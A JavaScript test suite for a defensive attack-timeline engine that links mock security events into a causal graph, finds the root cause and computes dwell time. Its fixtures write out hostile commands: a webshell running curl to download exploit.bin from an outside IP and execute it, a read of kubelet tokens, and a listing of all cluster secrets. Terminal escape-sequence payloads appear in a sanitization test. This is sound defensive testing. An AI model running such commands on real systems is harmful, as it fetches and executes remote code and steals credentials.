import assert from 'node:assert';
import React from 'react';
import {
  buildCausalTimeline,
  identifyRootCause,
  calculateDwellTime,
  renderAsciiTimeline,
  CAUSAL_RELATIONS
} from '../src/engine/timeline.js';
import { TimelineView } from '../src/ui/TimelineView.js';

async function runTests() {
  console.log('🧪 Testing Automated Root-Cause DAG Synthesis & Attack Timeline Engine...');

  const mockEvents = [
    {
      id: 'evt-1',
      timestamp: 1700000000000,
      type: 'NETWORK_INGRESS',
      title: 'Inbound HTTP Post on Port 8080',
      entity: 'web-prod',
      srcIp: '198.51.100.2',
      dstPort: 8080,
      mitreTechnique: 'T1190',
      severity: 'MEDIUM'
    },
    {
      id: 'evt-2',
      timestamp: 1700000002000, // +2s (within 10s network trigger window)
      type: 'PROCESS_EXEC',
      title: 'WebShell Invocation',
      entity: 'web-prod',
      pid: 200,
      ppid: 1,
      command: '/bin/bash -c curl -O http://198.51.100.2/exploit.bin',
      file: 'exploit.bin',
      mitreTechnique: 'T1505.003',
      severity: 'CRITICAL'
    },
    {
      id: 'evt-3',
      timestamp: 1700000006000, // +4s
      type: 'FILE_WRITE_THEN_EXEC',
      title: 'Execute Downloaded Exploit',
      entity: 'web-prod',
      pid: 205,
      ppid: 200, // child of PID 200
      command: 'chmod +x exploit.bin && ./exploit.bin',
      file: 'exploit.bin',
      mitreTechnique: 'T1059.004',
      severity: 'CRITICAL'
    },
    {
      id: 'evt-4',
      timestamp: 1700000020000, // +14s
      type: 'CREDENTIAL_ACCESS',
      title: 'Dumped Kubelet Secrets',
      entity: 'web-prod',
      pid: 205,
      command: 'cat /var/lib/kubelet/pods/token',
      mitreTechnique: 'T1003',
      severity: 'HIGH'
    },
    {
      id: 'evt-5',
      timestamp: 1700000035000, // +15s (within 60s credential to lateral window)
      type: 'LATERAL_MOVEMENT',
      title: 'API Lateral Query',
      entity: 'kube-apiserver',
      pid: 350,
      command: 'kubectl get secrets --all-namespaces',
      mitreTechnique: 'T1021',
      severity: 'CRITICAL'
    }
  ];

  // Test 1: DAG Construction
  const dag = buildCausalTimeline(mockEvents);
  assert.strictEqual(dag.nodes.length, 5, 'Must have 5 event nodes');
  assert.ok(dag.edges.length >= 3, 'Must establish causal relationships');

  // Verify specific causality links
  const netTriggerEdge = dag.edges.find(e => e.type === CAUSAL_RELATIONS.NETWORK_INITIATED);
  assert.ok(netTriggerEdge, 'Must synthesize NETWORK_INITIATED link between evt-1 and evt-2');
  assert.strictEqual(netTriggerEdge.from, 'evt-1');
  assert.strictEqual(netTriggerEdge.to, 'evt-2');

  const processSpawnEdge = dag.edges.find(e => e.type === CAUSAL_RELATIONS.SPAWNED_BY);
  assert.ok(processSpawnEdge, 'Must synthesize SPAWNED_BY link from PID 200 to child PID 205');
  assert.strictEqual(processSpawnEdge.from, 'evt-2');
  assert.strictEqual(processSpawnEdge.to, 'evt-3');

  const credLateralEdge = dag.edges.find(e => e.type === CAUSAL_RELATIONS.CREDENTIAL_STOLEN_THEN_USED);
  assert.ok(credLateralEdge, 'Must synthesize CREDENTIAL_STOLEN_THEN_USED link between dump and lateral query');
  console.log(`✔ Test 1 passed: buildCausalTimeline synthesized ${dag.edges.length} multi-modal causal edges.`);

  // Test 2: Root Cause Identification
  const rootResult = identifyRootCause(dag);
  assert.ok(rootResult.rootCauseNode, 'Must identify a root cause node');
  assert.strictEqual(rootResult.rootCauseNode.id, 'evt-1', 'Initial network ingress must be identified as root cause');
  assert.strictEqual(rootResult.cascadeLength >= 3, true, 'Cascade length must encompass downstream attack flow');
  assert.ok(rootResult.confidence >= 0.7, 'Confidence score must be high for full cascade');
  console.log(`✔ Test 2 passed: identifyRootCause pinpointed root cause [${rootResult.rootCauseNode.title}] with ${(rootResult.confidence * 100).toFixed(0)}% confidence.`);

  // Test 3: Dwell Time Calculation
  const dwell = calculateDwellTime(dag);
  // Total span: 1700000035000 - 1700000000000 = 35000ms = 35s
  assert.strictEqual(dwell.dwellTimeMs, 35000);
  assert.strictEqual(dwell.dwellTimeString, '35s');
  // First detection: evt-2 (timestamp: 1700000002000, 2s into attack)
  assert.strictEqual(dwell.timeToDetectMs, 2000);
  assert.strictEqual(dwell.timeToDetectString, '2s');
  // No containment event exists, so containment/remediation are null —
  // the last event time is not containment (sweep4 B-63).
  assert.strictEqual(dwell.containmentTime, null);
  assert.strictEqual(dwell.timeToRemediateMs, null);
  console.log(`✔ Test 3 passed: calculateDwellTime resolved dwell time: ${dwell.dwellTimeString}, MTTD: ${dwell.timeToDetectString}.`);

  // Test 4: ASCII Timeline Rendering
  const ascii = renderAsciiTimeline(dag);
  assert.ok(ascii.includes('VIGILANTE CAUSAL ATTACK TIMELINE'));
  assert.ok(ascii.includes('ROOT CAUSE'));
  assert.ok(ascii.includes('WebShell Invocation'));
  console.log('✔ Test 4 passed: renderAsciiTimeline generated comprehensive terminal visual tree.');

  // Test 5: React Ink TimelineView Component Instantiation
  const elem = React.createElement(TimelineView, { initialEvents: mockEvents });
  assert.ok(elem, 'TimelineView element must be instantiated successfully');
  console.log('✔ Test 5 passed: TimelineView component constructed cleanly with React.createElement.');

  // --- Sweep4 B-48: null timestamps stay null, epoch 0 preserved ---
  const tsDag = buildCausalTimeline([
    { id: 'epoch', timestamp: 0, type: 'FILE_WRITE', title: 'epoch write', entity: 'h1', file: 'x.sh', severity: 'LOW' },
    { id: 'later', timestamp: 1000, type: 'PROCESS_EXEC', title: 'exec', entity: 'h1', command: './x.sh', severity: 'HIGH' },
    { id: 'notime', type: 'PROCESS_EXEC', title: 'no time', entity: 'h1', command: 'id', severity: 'LOW' }
  ]);
  assert.strictEqual(tsDag.nodes[0].id, 'epoch', 'epoch 0 sorts first, not re-dated to now');
  assert.strictEqual(tsDag.nodes[0].timestamp, 0);
  assert.strictEqual(tsDag.nodes[0].isoTime, '1970-01-01T00:00:00.000Z');
  const noTimeNode = tsDag.nodes.find(n => n.id === 'notime');
  assert.strictEqual(noTimeNode.timestamp, null);
  assert.strictEqual(noTimeNode.isoTime, null);
  assert.strictEqual(tsDag.stats.unknownTimestampEvents, 1);
  assert.ok(tsDag.edges.every(e => e.heuristic === true), 'every edge labelled heuristic');
  assert.strictEqual(tsDag.heuristic, true);
  const fileEdge = tsDag.edges.find(e => e.type === CAUSAL_RELATIONS.FILE_WRITTEN_THEN_EXEC);
  assert.ok(fileEdge && fileEdge.from === 'epoch' && fileEdge.to === 'later');
  console.log('✔ Test 6 passed: null timestamps stay null, epoch 0 preserved, edges heuristic-labelled.');

  // --- Sweep4 B-48: lineage needs same entity + window; word-boundary path ---
  const crossHost = buildCausalTimeline([
    { id: 'p', timestamp: 1700000000000, type: 'PROCESS_EXEC', title: 'parent', entity: 'host-a', pid: 100, command: '/bin/sh', severity: 'LOW' },
    { id: 'c', timestamp: 1700000000000 + 11 * 24 * 3600 * 1000, type: 'PROCESS_EXEC', title: 'child', entity: 'host-b', pid: 101, ppid: 100, command: '/bin/sh', severity: 'LOW' }
  ]);
  assert.ok(!crossHost.edges.some(e => e.type === CAUSAL_RELATIONS.SPAWNED_BY),
    'cross-host, 11-days-apart pid match is not lineage');
  const substring = buildCausalTimeline([
    { id: 'w', timestamp: 1700000000000, type: 'FILE_WRITE', title: 'write a', entity: 'h1', file: 'a', severity: 'LOW' },
    { id: 'e', timestamp: 1700000001000, type: 'PROCESS_EXEC', title: 'cat data', entity: 'h1', command: 'cat data', severity: 'LOW' }
  ]);
  assert.ok(!substring.edges.some(e => e.type === CAUSAL_RELATIONS.FILE_WRITTEN_THEN_EXEC),
    "file 'a' must not substring-match 'cat data'");
  console.log('✔ Test 7 passed: lineage requires same entity/window; file-exec is whole-token.');

  // --- Sweep4 B-49: cap + per-event validation, no crash ---
  const malformed = buildCausalTimeline([
    null,
    42,
    'nope',
    { id: 'bad-ts', timestamp: 'not-a-date', type: 123, severity: 999, entity: 'h1' },
    { id: 'ok', timestamp: 1700000000000, type: 'PROCESS_EXEC', title: 'ok', entity: 'h1', severity: 'weird-sev' }
  ]);
  assert.strictEqual(malformed.stats.skippedEvents, 3);
  assert.strictEqual(malformed.stats.invalidTimestamps, 1);
  assert.strictEqual(malformed.nodes.length, 2);
  assert.strictEqual(malformed.nodes.find(n => n.id === 'bad-ts').timestamp, null);
  assert.strictEqual(malformed.nodes.find(n => n.id === 'bad-ts').severity, 'UNKNOWN',
    'numeric/unknown severity labelled UNKNOWN');
  assert.strictEqual(malformed.nodes.find(n => n.id === 'ok').severity, 'UNKNOWN');
  assert.throws(() => buildCausalTimeline({ events: [] }), TypeError);

  const many = Array.from({ length: 6000 }, (_, i) => ({
    id: `m-${i}`, timestamp: 1700000000000 + i * 1000, type: 'X', title: 'x', entity: 'h1', severity: 'LOW'
  }));
  const cappedDag = buildCausalTimeline(many);
  assert.strictEqual(cappedDag.nodes.length, 5000);
  assert.strictEqual(cappedDag.stats.truncated, true);
  assert.strictEqual(cappedDag.stats.truncatedCount, 1000);
  assert.strictEqual(cappedDag.stats.inputEvents, 6000);
  console.log('✔ Test 8 passed: events capped at 5000 with truncation reported; malformed events skipped with count.');

  // --- Sweep4 B-63/B-64: dwell containment, cyclic root, dup ids, sanitize ---
  const containedDag = buildCausalTimeline([
    { id: 'a', timestamp: 1700000000000, type: 'NETWORK_INGRESS', title: 'in', entity: 'h1', severity: 'LOW' },
    { id: 'b', timestamp: 1700000010000, type: 'PROCESS_EXEC', title: 'exec', entity: 'h1', severity: 'CRITICAL' },
    { id: 'c', timestamp: 1700000040000, type: 'CONTAINMENT', title: 'Workload isolated', entity: 'h1', severity: 'HIGH' }
  ]);
  const containedDwell = calculateDwellTime(containedDag);
  assert.strictEqual(containedDwell.containmentTime, new Date(1700000040000).toISOString());
  assert.strictEqual(containedDwell.timeToRemediateMs, 30000);
  const noTimeDwell = calculateDwellTime(buildCausalTimeline([{ id: 'x', type: 'X', entity: 'h1' }]));
  assert.strictEqual(noTimeDwell.dwellTimeMs, null);
  assert.strictEqual(noTimeDwell.containmentTime, null);

  const cyclicDag = {
    nodes: [{ id: 'a', title: 'A' }, { id: 'b', title: 'B' }],
    edges: [{ from: 'a', to: 'b' }, { from: 'b', to: 'a' }],
    adjacency: new Map([['a', [{ from: 'a', to: 'b' }]], ['b', [{ from: 'b', to: 'a' }]]]),
    inDegrees: new Map([['a', 1], ['b', 1]])
  };
  const cyclicRoot = identifyRootCause(cyclicDag);
  assert.strictEqual(cyclicRoot.rootCauseNode, null, 'cyclic graph has no honest root');
  assert.strictEqual(cyclicRoot.confidence, 0);
  assert.strictEqual(cyclicRoot.cyclic, true);
  assert.strictEqual(cyclicRoot.heuristic, true);

  const dupDag = buildCausalTimeline([
    { id: 'dup', timestamp: 1700000000000, type: 'X', title: 'first', entity: 'h1', severity: 'LOW' },
    { id: 'dup', timestamp: 1700000001000, type: 'X', title: 'second', entity: 'h1', severity: 'LOW' },
    { id: 'solo', timestamp: 1700000002000, type: 'X', title: 'solo', entity: 'h1', severity: 'LOW' }
  ]);
  assert.strictEqual(dupDag.nodes.length, 2);
  assert.strictEqual(dupDag.stats.duplicateIdsDropped, 1);
  assert.deepStrictEqual(dupDag.stats.duplicateIds, ['dup']);

  const evilDag = buildCausalTimeline([
    { id: 'evil', timestamp: 1700000000000, type: 'PROCESS_EXEC', title: 'pwn\u001b[31mRED\u0007', entity: 'h1\u001b]8;;http://x\u0007', command: 'id\u001b[2J', severity: 'bogus' }
  ]);
  const evilAscii = renderAsciiTimeline(evilDag);
  assert.ok(!evilAscii.includes('\u001b'), 'rendered timeline must not carry ESC');
  assert.ok(!evilAscii.includes('\u0007'), 'rendered timeline must not carry BEL');
  assert.ok(evilAscii.includes('[UNKNOWN]'), 'unknown severity labelled in render');
  const unknownTimeAscii = renderAsciiTimeline(buildCausalTimeline([{ id: 'nt', type: 'X', title: 'no time', entity: 'h1' }]));
  assert.ok(unknownTimeAscii.includes('unknown time'));
  console.log('✔ Test 9 passed: containment honest, cyclic root null, duplicate drops reported, render sanitized.');

  console.log('🎉 All Automated Root-Cause DAG Synthesis & Attack Timeline tests passed successfully!');
}

runTests().catch(err => {
  console.error('❌ Timeline tests failed:', err);
  process.exit(1);
});
